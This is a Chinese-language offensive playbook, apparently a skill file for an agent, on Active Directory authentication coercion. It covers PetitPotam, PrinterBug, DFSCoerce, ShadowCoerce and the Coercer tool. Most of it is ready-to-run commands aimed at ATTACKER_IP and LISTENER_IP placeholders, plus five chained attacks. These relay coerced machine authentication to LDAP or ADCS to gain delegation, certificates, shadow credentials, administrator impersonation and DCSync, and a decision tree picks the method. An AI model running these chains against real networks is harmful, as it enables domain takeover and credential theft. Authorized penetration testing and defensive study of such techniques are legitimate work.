# 认证强制（Coercion）方法

> **加载判据**：当你需要详细的认证强制方法对比、RPC 函数级细节，以及 Coercer 工具用法时加载。
## 1. 强制方法矩阵

| 方法 | RPC 接口 | 函数 | 协议 | 认证类型 | 需要凭据？ | 目标 |
|---|---|---|---|---|---|---|
| **PetitPotam** | MS-EFSR (lsarpc) | EfsRpcOpenFileRaw 及其变体 | SMB (445) | 机器账户 | 否（未打补丁时可匿名） | DC / 任意 |
| **PrinterBug** | MS-RPRN (spoolss) | RpcRemoteFindFirstPrinterChangeNotificationEx | SMB (445) | 机器账户 | 是（域用户） | 任意开启了 Spooler 的主机 |
| **DFSCoerce** | MS-DFSNM (netdfs) | NetrDfsRemoveStdRoot / NetrDfsAddStdRoot | SMB (445) | 机器账户 | 是（域用户） | DC |
| **ShadowCoerce** | MS-FSRVP (fssagent) | IsPathShadowCopied / IsPathSupported | SMB (445) | 机器账户 | 是（域用户） | 文件服务器 |
| **MSEven** | MS-EVEN (eventlog) | ElfrOpenBELW | SMB (445) | 机器账户 | 是（域用户） | 任意 |
| **CheeseOunce** | MS-EVEN | OpenEventLogW（经命名管道） | SMB (445) | 机器账户 | 是 | 任意 |
## 2. PETITPOTAM — MS-EFSR 滥用

### 匿名（未打补丁 / 配置错误）

```bash
# 原始 PetitPotam — 匿名
PetitPotam.py LISTENER_IP TARGET_IP

# 指定 EFS 函数：
PetitPotam.py -method EfsRpcOpenFileRaw LISTENER_IP TARGET_IP
PetitPotam.py -method EfsRpcEncryptFileSrv LISTENER_IP TARGET_IP
```

### 已认证

```bash
# 携带凭据（已打补丁的系统上必需）
PetitPotam.py -u user -p password -d domain.com LISTENER_IP TARGET_IP
```

### EFS RPC 函数变体

| 函数 | 是否已修补？ | 说明 |
|---|---|---|
| `EfsRpcOpenFileRaw` | 已修补（2021 年 11 月） | PetitPotam 最初使用的函数 |
| `EfsRpcEncryptFileSrv` | 后续修补 | 替代函数 |
| `EfsRpcDecryptFileSrv` | 部分修补 | 可能仍然有效 |
| `EfsRpcQueryUsersOnFile` | 部分修补 | 可能仍然有效 |
| `EfsRpcQueryRecoveryAgents` | 部分修补 | 可能仍然有效 |
| `EfsRpcFileKeyInfo` | 视情况而定 | 需针对目标逐一确认 |
## 3. PRINTERBUG — MS-RPRN（SPOOLSAMPLE）

### 前置条件
- 目标上 Print Spooler 服务正在运行
- 拥有有效的域凭据

```bash
# SpoolSample（Windows）
SpoolSample.exe TARGET_HOST LISTENER_HOST

# printerbug.py（Impacket）
printerbug.py DOMAIN/user:password@TARGET_IP LISTENER_IP

# Dementor（Python）
python3 dementor.py -d domain.com -u user -p password LISTENER_IP TARGET_IP
```

### 检查 Spooler 是否在运行

```bash
# 从 Linux
rpcdump.py DOMAIN/user:pass@TARGET_IP | grep -i spoolss

# CrackMapExec
crackmapexec smb TARGET_IP -u user -p pass -M spooler
```## 4. DFSCOERCE — MS-DFSNM

```bash
# DFSCoerce
python3 dfscoerce.py -u user -p password -d domain.com LISTENER_IP TARGET_IP

# 指定函数
python3 dfscoerce.py -u user -p password -d domain.com \
  -method NetrDfsRemoveStdRoot LISTENER_IP TARGET_IP
```

### MS-DFSNM 函数

| 函数 | 说明 |
|---|---|
| `NetrDfsRemoveStdRoot` | 主要强制函数 |
| `NetrDfsAddStdRoot` | 替代函数 |
## 5. SHADOWCOERCE — MS-FSRVP

利用 File Server VSS Agent Service（要求该服务正在运行 —— 在文件服务器上很常见）。

```bash
# ShadowCoerce
python3 shadowcoerce.py -u user -p password -d domain.com LISTENER_IP TARGET_IP
```

### MS-FSRVP 函数

| 函数 | 说明 |
|---|---|
| `IsPathShadowCopied` | 主要函数 |
| `IsPathSupported` | 替代函数 |
| `GetShareMapping` | 另一变体 |
## 6. COERCER — 自动化发现工具

[Coercer](https://github.com/p0dalirius/Coercer) 可自动化测试所有已知强制方法。

```bash
# 扫描目标上可用的强制方法
coercer scan -u user -p password -d domain.com -t TARGET_IP

# 使用所有可用方法进行强制
coercer coerce -u user -p password -d domain.com -t TARGET_IP -l LISTENER_IP

# 指定方法
coercer coerce -u user -p password -d domain.com -t TARGET_IP -l LISTENER_IP \
  --filter-method-name EfsRpcOpenFileRaw

# 匿名扫描
coercer scan -t TARGET_IP

# 按协议过滤
coercer coerce -u user -p password -d domain.com -t TARGET_IP -l LISTENER_IP \
  --filter-protocol-name MS-EFSR
```

### 解读 Coercer 输出

```
[+] MS-EFSR - EfsRpcOpenFileRaw      → 正在监听？快做中继！
[+] MS-RPRN - RpcRemoteFindFirst...   → Spooler 在运行，可利用
[-] MS-FSRVP - IsPathShadowCopied    → 服务未运行
[-] MS-DFSNM - NetrDfsRemoveStdRoot  → 拒绝访问（不是 DC？）
```## 7. 强制 + 中继的组合攻击

### 组合 1：PetitPotam + LDAP 中继 → RBCD

```bash
# 终端 1：启动中继
ntlmrelayx.py -t ldap://DC02_IP --delegate-access -smb2support

# 终端 2：强制 DC01 认证
PetitPotam.py ATTACKER_IP DC01_IP

# 结果：在 DC01$ 上设置 RBCD → 冒充管理员访问 DC01
getST.py -spn cifs/DC01.domain.com -impersonate administrator DOMAIN/'EVIL$':'pass'
```

### 组合 2：PrinterBug + 非约束委派

```bash
# 在具备非约束委派的已失陷主机上：
Rubeus.exe monitor /interval:5 /nowrap /targetuser:DC01$

# 从任意位置触发：
printerbug.py DOMAIN/user:pass@DC01 UNCONSTRAINED_HOST

# 捕获 DC01$ 的 TGT → 执行 DCSync
```

### 组合 3：PetitPotam + ADCS 中继（ESC8）

```bash
# 终端 1：中继到 ADCS
ntlmrelayx.py -t http://CA_HOST/certsrv/certfnsh.asp -smb2support \
  --adcs --template DomainController

# 终端 2：强制 DC 认证
PetitPotam.py ATTACKER_IP DC01_IP

# 结果：取得 DC01$ 的证书 → 认证 → DCSync
certipy auth -pfx dc01.pfx -dc-ip DC02_IP
```

### 组合 4：mitm6 + LDAP 中继 → Shadow Credentials

```bash
# 终端 1：mitm6 接管 DNS
mitm6 -d domain.com

# 终端 2：中继到 LDAP 并写入 shadow credentials
ntlmrelayx.py -6 -t ldap://DC_IP -wh fake-wpad.domain.com --shadow-credentials -smb2support

# 结果：在受害机器上写入 shadow credential → PKINIT 认证
```

### 组合 5：WebDAV 强制 + LDAP 中继（绕过 SMB 签名）

```bash
# 终端 1：启动中继
ntlmrelayx.py -t ldap://DC_IP --delegate-access -smb2support

# 终端 2：通过 WebDAV 强制（基于 HTTP，不受 SMB 签名限制）
PetitPotam.py ATTACKER@80/test WORKSTATION_IP
# 工作站的 WebClient 服务发出基于 HTTP 的 NTLM → 可干净中继
```## 8. 强制方法选择树

```
需要强制目标发起认证
│
├── 目标是域控制器？
│   ├── PetitPotam（未修补时可匿名）
│   ├── PetitPotam（已认证 — 最可靠）
│   ├── DFSCoerce（若安装了 DFS 角色）
│   └── PrinterBug（若 Spooler 在运行 — 现代 DC 上少见）
│
├── 目标是文件服务器？
│   ├── ShadowCoerce（若 FSRVP agent 在运行）
│   ├── PetitPotam（已认证）
│   └── PrinterBug（若 Spooler 在运行）
│
├── 目标是工作站？
│   ├── PrinterBug（Spooler 通常都在运行）
│   ├── PetitPotam（已认证）
│   └── WebDAV 强制（若 WebClient 在运行 — 基于 HTTP！）
│
├── 无可用凭据？
│   ├── PetitPotam 匿名（仅未修补系统）
│   ├── Responder 投毒（被动捕获）
│   └── mitm6（DHCPv6 DNS 接管）
│
├── 需要基于 HTTP 的 NTLM（绕过 SMB 签名）？
│   ├── 从工作站进行 WebDAV 强制
│   └── mitm6 触发 WPAD
│
└── 不确定哪种有效？
    └── 使用 Coercer：coercer scan -t TARGET
```
